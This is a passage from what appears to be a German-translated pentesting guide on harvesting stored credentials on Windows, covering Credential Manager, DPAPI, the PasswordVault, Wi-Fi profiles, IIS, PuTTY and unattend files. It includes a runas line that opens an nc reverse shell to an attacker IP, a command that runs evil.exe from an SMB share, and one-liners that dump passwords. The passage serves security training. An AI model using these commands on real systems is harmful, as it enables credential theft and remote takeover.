Von [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
Der Windows-Tresor speichert Benutzeranmeldeinformationen für Server, Websites und andere Programme, mit denen sich **Windows** **Benutzer automatisch anmelden** kann. Auf den ersten Blick könnte das so klingen, als könnten Benutzer Zugangsdaten für Websites wie Facebook, Twitter oder Gmail speichern und sich dann automatisch im Browser anmelden lassen. So funktioniert es jedoch nicht.

Der Windows-Tresor speichert Zugangsdaten, mit denen Windows Benutzer automatisch anmelden kann, Das bedeutet, dass jede **Windows-Anwendung, die Zugangsdaten für den Zugriff auf eine Ressource benötigt** (einen Server oder eine Website), **den Anmeldeinformations-Manager** und den Windows-Tresor nutzen und die bereitgestellten Zugangsdaten verwenden kann, anstatt dass Benutzer ständig ihren Benutzernamen und ihr Kennwort eingeben müssen.

Wenn Anwendungen nicht mit dem Anmeldeinformations-Manager interagieren, können sie die Zugangsdaten für eine bestimmte Ressource meines Erachtens nicht verwenden. Wenn deine Anwendung also den Tresor nutzen soll, muss sie irgendwie **mit dem Anmeldeinformations-Manager kommunizieren und die Zugangsdaten für diese Ressource** aus dem standardmäßigen Tresor-Speicher anfordern.

Verwende `cmdkey`, um die gespeicherten Zugangsdaten auf dem Rechner aufzulisten.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

Anschließend kannst du `runas` mit der Option `/savecred` verwenden, um die gespeicherten Zugangsdaten zu nutzen. Das folgende Beispiel ruft eine Remote-Binärdatei über eine SMB-Freigabe auf.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

Verwendung von `runas` mit einem bereitgestellten Satz von Zugangsdaten.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

Beachten Sie, dass mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html), oder über das [PowerShell-Modul von Empire](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1).

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP PasswordVault / Anmeldeinformationsspeicher

Moderne Windows-UWP-Anwendungen, Microsoft Edge und moderne Systemdienste speichern Authentifizierungstoken und Klartextpasswörter im `PasswordVault` der Universellen Windows-Plattform (UWP) (in `vaultcmd` auch als `Web Credentials` verfügbar). Dieser Speicherbereich ist sitzungsisoliert und kann ohne Administratorrechte oder `SeDebugPrivilege`-Berechtigung nativ entschlüsselt werden.

Führen Sie diesen PowerShell-Befehl in der aktiven Sitzung des Benutzers aus, um sofort alle gespeicherten Benutzernamen und Klartextpasswörter auszulesen und zu entschlüsseln:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

Die **Datenschutz-API (DPAPI)** bietet eine Methode zur symmetrischen Verschlüsselung von Daten und wird vorwiegend im Windows-Betriebssystem zur symmetrischen Verschlüsselung asymmetrischer privater Schlüssel verwendet. Bei dieser Verschlüsselung wird ein Benutzer- oder Systemgeheimnis genutzt, um die Entropie deutlich zu erhöhen.

**DPAPI ermöglicht die Verschlüsselung von Schlüsseln mit einem symmetrischen Schlüssel, der aus den Anmeldegeheimnissen des Benutzers abgeleitet wird**. Bei der Systemverschlüsselung werden die Domänenauthentifizierungsgeheimnisse des Systems verwendet.

Mit DPAPI verschlüsselte RSA-Benutzerschlüssel werden im Verzeichnis `%APPDATA%\Microsoft\Protect\{SID}` gespeichert, wobei `{SID}` die [Sicherheitskennung](https://en.wikipedia.org/wiki/Security_Identifier) des Benutzers bezeichnet. **Der DPAPI-Schlüssel, der sich zusammen mit dem Hauptschlüssel zum Schutz der privaten Schlüssel des Benutzers in derselben Datei befindet**, besteht in der Regel aus 64 Byte zufälliger Daten. (Beachten Sie, dass der Zugriff auf dieses Verzeichnis eingeschränkt ist, sodass der Inhalt nicht mit dem `dir`-Befehl in CMD aufgelistet werden kann, wohl aber mit PowerShell).

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

Sie können das **mimikatz-Modul** `dpapi::masterkey` mit den entsprechenden Argumenten (`/pvk` oder `/rpc`) verwenden, um ihn zu entschlüsseln.

Die **durch das Hauptkennwort geschützten Anmeldedatendateien** befinden sich üblicherweise unter:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Mit dem **mimikatz-Modul** `dpapi::cred` können Sie die Datei mit dem passenden `/masterkey` entschlüsseln.\
Mit dem Modul `sekurlsa::dpapi` können Sie **viele DPAPI-** **Hauptschlüssel** aus dem **Speicher** extrahieren (sofern Sie Root-Rechte haben).


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>PowerShell-Anmeldeinformationen

**PowerShell-Anmeldeinformationen** werden häufig für **Skripte** und Automatisierungsaufgaben verwendet, um Anmeldedaten bequem verschlüsselt zu speichern. Sie werden durch **DPAPI** geschützt. Das bedeutet in der Regel, dass sie nur von demselben Benutzer auf demselben Computer entschlüsselt werden können, auf dem sie erstellt wurden.

Eine exportierte Anmeldeinformation kann einen beliebigen Dateinamen oder einen Pfad mit der Endung `.xml` haben. Wenn ein Skript oder eine Dateiinventarisierung auf eine solche Datei verweist, ermitteln Sie das tatsächliche Profilverzeichnis des Kontos, statt `C:\Users` vorauszusetzen: [Windows kann Profile auch an anderen Speicherorten ablegen](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). Eine lesbare Datei ist lediglich ein Hinweis; [Windows `Export-Clixml` bindet eine verschlüsselte Anmeldeinformation an den exportierenden Benutzer und Computer](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml), und jedes wiederhergestellte Konto muss außerdem über die erforderlichen Rechte für den vorgesehenen Dienst verfügen. Prüfen Sie zunächst Pfade und ACLs, ohne bei der routinemäßigen Aufzählung verschlüsselte oder Klartextwerte auszugeben.

Um PowerShell-Anmeldeinformationen aus der Datei, in der sie gespeichert sind, zu **entschlüsseln** , können Sie Folgendes tun:

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>WLAN

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>Gespeicherte RDP-Verbindungen

Sie finden sie unter `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
und in `HKCU\Software\Microsoft\Terminal Server Client\Servers\`

### <span class="translation-source-anchor" id="recently-run-commands"></span>Zuletzt ausgeführte Befehle

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**Manager für Remotedesktop-Anmeldeinformationen**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

Verwenden Sie das Modul `dpapi::rdg` von **Mimikatz** mit dem passenden `/masterkey`, um beliebige .rdg-Dateien zu **entschlüsseln**\
Mit dem Mimikatz-Modul `sekurlsa::dpapi` können Sie **viele DPAPI-Masterschlüssel** aus dem Arbeitsspeicher extrahieren.

**mRemoteNG verwendet einen anderen Verbindungsspeicher.** Untersuchen Sie lesbare XML-Dateien unter `%APPDATA%\mRemoteNG` und in den Dokumenten des Benutzers, darunter Dateien mit gewöhnlichen Namen wie `config.xml`. Ermitteln Sie das Verbindungsschema und die verschlüsselten `Password`-Attribute, bevor Sie eine XML-Datei als Hinweis auf Anmeldedaten behandeln. Der gespeicherte Wert ist kein DPAPI-/RDCMan-Kennwort; die Wiederherstellung hängt von den Verschlüsselungseinstellungen der Datei und davon ab, ob ein benutzerdefiniertes Masterkennwort verwendet wurde. Geben Sie bei einer umfassenden Suche keine verschlüsselten Werte aus.

**Profil-Exporte von Remote Desktop Plus** können auch in Benutzerverzeichnissen oder einem freigegebenen Verwaltungsordner lesbar sein. Ein älterer Export namens `profiles.xml` enthält `Data/Profile`-Einträge mit den Elementen `ProfileName`, `Password` und `Secure`. Behandeln Sie ein nicht leeres Kennwortelement als Hinweis auf Anmeldedaten, ohne es auszugeben oder davon auszugehen, dass es im Klartext vorliegt: [Der Anbieter weist darauf hin](https://www.donkz.nl/), dass der Profilschutz an das erstellende Benutzerkonto und den Computer gebunden sein oder weniger streng konfiguriert werden kann. Prüfen Sie Herkunft und Wiederherstellungsbedingungen der Datei, bevor Sie sich darauf verlassen.

### <span class="translation-source-anchor" id="sticky-notes"></span>Kurznotizen

Viele verwenden die Kurznotizen-App auf Windows-Arbeitsstationen, um **Kennwörter** und andere Informationen zu speichern, ohne zu wissen, dass es sich um eine Datenbankdatei handelt. Diese Datei befindet sich unter `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` und ist immer eine Suche und Prüfung wert.

Manche speichern Kennwörter und andere Informationen in Kurznotiz-Apps. Die vorinstallierte Kurznotizen-App von Microsoft speichert Notizen üblicherweise unter `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`; ältere oder andere Apps verwenden möglicherweise andere Speicherorte im Benutzerprofil, einschließlich LevelDB. Ermitteln Sie die installierte App und das Speicherformat, bevor Sie aus einer fehlenden SQLite-Datei schließen, dass keine Notizen vorhanden sind.

Wenn Kurznotizen SQLite mit Write-Ahead-Logging verwendet, enthält eine Kopie von `plum.sqlite` allein möglicherweise keine kürzlich festgeschriebenen Notizen. Bewahren Sie die passende Datei `plum.sqlite-wal` zusammen mit einer konsistenten Kopie der Datenbank auf und fügen Sie, sofern verfügbar, `plum.sqlite-shm` hinzu. Der Shared-Memory-Index kann neu erstellt werden, das WAL gehört jedoch zum dauerhaften Zustand der Datenbank. Siehe [die WAL-Dokumentation von SQLite](https://www.sqlite.org/wal.html). Ein Hinweis, der einen Kontonamen oder ein Passwort enthält, ist lediglich ein Anhaltspunkt für Zugangsdaten: Überprüfen Sie Konto, zulässige Zugriffsrechte und die Wiederverwendung des Passworts separat. Ein verschlüsselter Eintrag in einem Passwortmanager erfordert zusätzlich den tatsächlichen Entschlüsselungsschlüssel und eine anwendungsspezifische Interpretation, bevor er eine Anmeldung mit höheren Berechtigungen belegen kann.

### AppCmd.exe

**Beachten Sie, dass Sie zum Wiederherstellen von Passwörtern aus AppCmd.exe Administrator sein und die Anwendung mit einer hohen Integritätsstufe ausführen müssen.**\
**AppCmd.exe** befindet sich im Verzeichnis `%systemroot%\system32\inetsrv\`.\
Wenn diese Datei vorhanden ist, wurden möglicherweise **Anmeldedaten** konfiguriert, die **wiederhergestellt** werden können.

Dieser Code wurde aus [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1) extrahiert:

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

Prüfen Sie, ob `C:\Windows\CCM\SCClient.exe` vorhanden ist.\
Installationsprogramme werden mit SYSTEM-Berechtigungen**ausgeführt**, viele sind anfällig für **DLL-Sideloading (Informationen von** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)).

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>Dateien und Registrierung (Anmeldedaten)

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>Registrierungsartefakte für Anmeldedaten von Supporttools

Manche ältere Fernsupport-Installationen enthalten unter festgelegten Anwendungsschlüsseln in der Registrierung weiterhin passwortbezogene Wertnamen. Laut der [Erklärung des Herstellers zum Registrierungsschlüssel](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988) kennzeichnete beispielsweise `SecurityPasswordAES` von TeamViewer in Versionen vor Version 9 ein konfiguriertes statisches Sitzungspasswort. Ein Wertnamen-Marker ist lediglich ein Prüfhinweis: Überprüfen Sie die installierte Version, lesbare Wertdaten, das Format und das aktuelle Authentifizierungsverhalten, bevor Sie diese Zugangsdaten bewerten. Für den Wechsel von einem Fernsupport-Passwort zu einem Windows-Konto mit höheren Berechtigungen müssen außerdem die tatsächliche Wiederverwendung des Passworts und die Berechtigung für dieses Konto nachgewiesen werden. Geben Sie Chiffretext und wiederhergestellte Passwörter nicht in routinemäßigen Enumerationsausgaben aus.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>Freigegebene Tabellen mit geschützten Arbeitsblättern

Wenn der Verdacht besteht, dass eine lesbare freigegebene Arbeitsmappe Kontodaten enthält, unterscheiden Sie **Dateiverschlüsselung** vom Schutz des Arbeitsblatts oder ausgeblendeten Spalten. [Microsoft weist darauf hin](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel), dass der Arbeitsblattschutz die Bearbeitung steuert und keine Sicherheitsfunktion ist; er belegt für sich genommen nicht, dass die Inhalte der Arbeitsmappe verschlüsselt sind. Prüfen Sie nur autorisierte, relevante Dateien und vermeiden Sie es, bei einer umfassenden Enumeration mögliche Geheimnisse auszugeben. Ein lesbarer `.xlsx`-Pfad, ein geschütztes Arbeitsblatt oder eine ausgeblendete Spalte allein beweist weder, dass Anmeldedaten vorhanden sind, noch, dass ein Konto über höhere Berechtigungen verfügt; überprüfen Sie die tatsächlichen Daten und die aktuellen Kontorechte separat.

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>Von CI-Servern gespeicherte Änderungspatches

Ein CI-Server kann eingereichte Quellcodeänderungen auch nach Abschluss des Builds in seinem Datenverzeichnis speichern. [TeamCity dokumentiert](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html) `system/changes` als Speicherort für Änderungen aus Remote-Runs; das Datenverzeichnis kann konfiguriert werden und befindet sich nicht unbedingt unter `ProgramData`. Ein lesbarer Patch kann entfernte oder hinzugefügte Verweise auf eine Anmeldedatendatei, einen Verschlüsselungsschlüssel oder ein Skript enthalten, das beides verwendet. Ein PowerShell-Workflow mit `ConvertTo-SecureString -Key` benötigt beispielsweise sowohl den AES-Schlüssel als auch die verschlüsselte Zeichenfolge; [Microsoft dokumentiert](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring), dass der Schlüssel separat bereitgestellt wird. Prüfen Sie zunächst nur zugängliche Patchnamen und untersuchen Sie anschließend relevante Inhalte im Rahmen der Berechtigung, ohne bei routinemäßigen Auflistungen Geheimnisse auszugeben. Ein Patchpfad, ein verschlüsselter Wert oder ein Schlüsselverweis allein beweist weder, dass gültige Anmeldedaten vorliegen, noch dass Zugriff mit höheren Berechtigungen möglich ist. Beschränken Sie die ACLs der Datenverzeichnisse und vermeiden Sie es, Geheimnisse in Build-Änderungen zu übernehmen.

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>Benutzerdefinierte Rotation des lokalen Administratorkennworts

Ein selbst entwickeltes Tool zur Kennwortrotation speichert möglicherweise ein verschlüsseltes lokales Administratorkennwort in einem lokalen Dienst und legt gleichzeitig die Anmeldedaten für den Datenspeicher in einer lesbaren Datei `.env` oder neben der Updater-Binärdatei ab. Prüfen Sie gemeinsam die geplante Aufgabe des Updaters, das Konto, die ACLs der Konfiguration, den Listener und die Berechtigungen des Datenspeichers. Ein nur an die Loopback-Schnittstelle gebundener Datenspeicher ist für einen lokalen Benutzer mit gültigen Anmeldedaten dennoch erreichbar; die Authentifizierung allein beweist jedoch nicht, dass dieser Benutzer die relevanten Datensätze lesen darf. Wenn das Verschlüsselungs-Seed oder Schlüsselmaterial neben dem Chiffretext zugänglich ist, prüfen Sie zunächst die genaue Schlüsselableitung, bevor Sie der Verschlüsselung vertrauen. Ein Verfahren, das deterministisch aus einem offengelegten Seed mithilfe von Go-[`math/rand`](https://pkg.go.dev/math/rand) einen AES-Schlüssel ableitet, eignet sich nicht zum Schutz dieses Kennworts; Go weist darauf hin, dass dieses Paket für sicherheitskritische Zufallszahlen ungeeignet ist. Vergewissern Sie sich, dass ein wiederhergestelltes Kennwort noch gültig ist und zu einem Konto der lokalen Administratorengruppe gehört, bevor Sie es als möglichen Weg zu höheren Berechtigungen betrachten. Eine geplante Aufgabe, ein `.env`-Pfad oder ein verschlüsselter Blob allein belegt keine dieser Voraussetzungen. Geben Sie Kennwörter und Schlüsselmaterial nicht bei routinemäßigen Auflistungen aus.

Verwenden Sie [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview) für verwaltete lokale Administratorkennwörter. Dessen Verzeichnis- oder Entra-gestützte Speicherung und Zugriffskontrollen unterscheiden sich von einem benutzerdefinierten lokalen Datenspeicher; [Elasticsearch-Rollen](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) entscheiden ebenfalls darüber, ob ein authentifizierter Benutzer des Datenspeichers einen bestimmten Index lesen kann.

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Java-Server-Plugin-Archive und die Wiederverwendung von Anmeldedaten

Einige Java-Server-Plugins werden als JAR-Archive im Verzeichnis `plugins` eines Servers bereitgestellt. Ein lesbares benutzerdefiniertes Plugin kann eine Konfiguration oder einen Bytecode mit eingebetteten Dienstanmeldedaten enthalten. Untersuchen Sie das Archiv nur mit entsprechender Berechtigung und geben Sie wiederhergestellte Geheimnisse nicht bei routinemäßigen Auflistungen aus. Ein Plugin-Pfad allein beweist nicht, dass ein Geheimnis vorhanden ist. Mit einem wiederhergestellten Dienstkennwort lassen sich nur dann höhere Berechtigungen erlangen, wenn es auch für ein Konto mit höheren Berechtigungen gültig ist. Prüfen Sie die relevanten Datei-ACLs und ersetzen Sie wiederverwendete Anmeldedaten durch jeweils eigene Geheimnisse. Siehe den [Leitfaden zur Plugin-Installation von PaperMC](https://docs.papermc.io/paper/adding-plugins/) für die Verzeichnisstruktur und die [JAR-Dokumentation von Oracle](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html) für den Archivinhalt.

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Zugangsdaten der eingebetteten Datenbank von Openfire

Bei einer Openfire-Installation mit eingebetteter Datenbank kann sich `openfire.script` unter `Openfire\embedded-db` befinden. Wenn das aktuelle Konto die Datei lesen kann, prüfen Sie gemeinsam die `OFUSER`-Datensätze und die Eigenschaft `passwordKey`. Laut der [Dokumentation zu Benutzeranbietern](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) von Openfire können Passwörter im Klartext oder verschlüsselt mit einem in dieser Eigenschaft gespeicherten Schlüssel abgelegt werden. Ein wiederhergestelltes Passwort ist für eine Rechteausweitung nur relevant, wenn es für eine Identität mit höheren Berechtigungen noch gültig ist; allein der Dateiname belegt weder Lesezugriff noch die Wiederverwendung von Zugangsdaten. Der Pfad dient als Hinweis für die Bestandsaufnahme. Datenbankinhalte und Zugangsdaten sollten daher nicht in der routinemäßigen Auflistung erscheinen.

Die separate Datei `Openfire\conf\openfire.xml` kann die konfigurierten Ports und die Bind-Schnittstelle der Administrationskonsole offenlegen, auch wenn eine externe Datenbank verwendet wird. Openfire bindet seine Administrationskonsole üblicherweise an die Loopback-Schnittstelle. Ein lokales Konto kann die Adresse dennoch erreichen, sofern der Listener läuft. Prüfen Sie gemeinsam den tatsächlichen Listener, die autorisierte Administratorrolle, die Richtlinie für Plugin-Uploads und die Identität des Openfire-Dienstes. Ein Administrator, der ein Plugin installieren kann, kann dafür sorgen, dass Plugin-Code im Kontext des Dienstes ausgeführt wird. Das kann weitreichende Berechtigungen bedeuten, wenn der Dienst als LocalSystem läuft. Ein übereinstimmendes Kontopasswort oder ein lesbarer Konfigurationspfad allein belegt weder den Zugriff auf die Administrationskonsole noch die Ausführung von Code. Siehe den [Installations- und Plugin-Verwaltungsleitfaden des Anbieters](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) und die [API-Eigenschaft für Plugin-Uploads](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html) des Anbieters.

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>Konfiguration des forensischen Verwaltungsservers

Velociraptor-Serverkonfigurationen, die üblicherweise `server.config.yaml` heißen, können den `CA.private_key` der internen Zertifizierungsstelle enthalten. Wenn ein Benutzer mit geringeren Berechtigungen diesen Schlüssel lesen kann, kann er möglicherweise ein API-Clientzertifikat ausstellen. Ob dies zu höheren Berechtigungen führt, hängt von den Benutzerrollen auf dem Server, der Erreichbarkeit der API und der Identität ab, unter der der Server oder der Ziel-Agent ausgeführt wird. Eine Clientkonfiguration enthält anderes Material; ihr Fund belegt keinen Zugriff auf die Server-Zertifizierungsstelle. Manche Bereitstellungen bewahren den privaten Schlüssel der Zertifizierungsstelle offline auf. Daher kann es sein, dass eine lesbare Serverkonfiguration den Signaturschlüssel nicht enthält.

Prüfen Sie auf einem Windows-Server die ACL der **Server** -Konfiguration im Installationsverzeichnis sowie etwaiger geschützter Sicherungskopien. Ein möglicher Speicherort ist `%ProgramFiles%\VelociraptorServer\server.config.yaml`; verwenden Sie den für den Dienst konfigurierten Pfad, falls dieser abweicht. Stellen Sie sicher, dass die aktuelle Identität die Datei lesen kann und dass `CA.private_key` tatsächlich vorhanden ist. Geben Sie den privaten Schlüssel nicht in Protokollen oder Ausgaben der Bestandsaufnahme aus. Der `config api_client`-Workflow des Anbieters verwendet den CA-Schlüssel, um ein Clientzertifikat auszustellen. Dafür ist jedoch auch eine wirksame serverseitige Rolle erforderlich; für deren Erstellung oder Änderung kann Schreibzugriff auf den Datenspeicher oder ein Neustart nötig sein. Eine vorhandene privilegierte Serveridentität kann einen Zugangsweg bieten, selbst wenn diese Schreibzugriffe nicht verfügbar sind. API-Abfragen mit Ausführungsrechten werden im jeweiligen Server- oder Agent-Kontext ausgeführt, der hoch privilegiert sein kann.

Schützen Sie die Serverkonfiguration und Sicherungskopien mit restriktiven ACLs, bewahren Sie den CA-Signaturschlüssel nach Möglichkeit offline auf und beschränken Sie API-Rollen sowie den Zugriff auf Listener. Siehe die [Velociraptor-API-Dokumentation](https://docs.velociraptor.app/docs/server_automation/server_api/) und die [Anleitung zur Sicherheitskonfiguration](https://docs.velociraptor.app/docs/deployment/security/).

### <span class="translation-source-anchor" id="putty-creds"></span>Putty-Zugangsdaten

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY ist ein separater Sitzungsmanager. Sein natives verschlüsseltes Speicherelement kann sich unter `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat` befinden. Eine exportierte Sitzungssicherung kann dagegen den Namen `sessions-backup.dat` tragen und an einem anderen Ort gespeichert sein. Laut dem [Exportleitfaden von SolarWinds](https://thwack.solarwinds.com/discussion/comment/115591) sind Exporte passwortverschlüsselt und können Sitzungen, Schlüssel, Skripte, Tags und Beziehungen enthalten; im [Supportforum](https://thwack.solarwinds.com/discussion/4520/saved-session-lost) wird der native Speicherort genannt. Prüfen Sie zuerst Dateiberechtigungen und Pfade. Das Auffinden einer der beiden Dateien verrät weder ihr Passwort noch belegt es, dass darin gespeicherte Zugangsdaten noch gültig sind oder höhere Berechtigungen besitzen.

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>Putty-SSH-Hostschlüssel

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>SSH-Schlüssel in der Registrierung

SSH-Private-Keys können im Registrierungsschlüssel `HKCU\Software\OpenSSH\Agent\Keys` gespeichert werden. Prüfen Sie daher, ob sich dort etwas Interessantes befindet:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

Wenn Sie einen Eintrag unter diesem Pfad finden, handelt es sich wahrscheinlich um einen gespeicherten SSH-Schlüssel. Er ist verschlüsselt gespeichert, lässt sich aber mit [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract) leicht entschlüsseln.\
Weitere Informationen zu dieser Technik finden Sie hier: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

Wenn der Dienst `ssh-agent` nicht ausgeführt wird und beim Systemstart automatisch gestartet werden soll, führen Sie Folgendes aus:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> Diese Technik scheint nicht mehr zu funktionieren. Ich habe einige SSH-Schlüssel erstellt, sie mit `ssh-add` hinzugefügt und mich per SSH bei einem Rechner angemeldet. Die Registrierung HKCU\Software\OpenSSH\Agent\Keys ist nicht vorhanden, und Procmon hat während der Authentifizierung mit asymmetrischen Schlüsseln keine Verwendung von `dpapi.dll` festgestellt.

### <span class="translation-source-anchor" id="unattended-files"></span>Unbeaufsichtigte Dateien

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

Sie können auch mit **metasploit** nach diesen Dateien suchen: _post/windows/gather/enum_unattend_

Beispielinhalt:

```xml
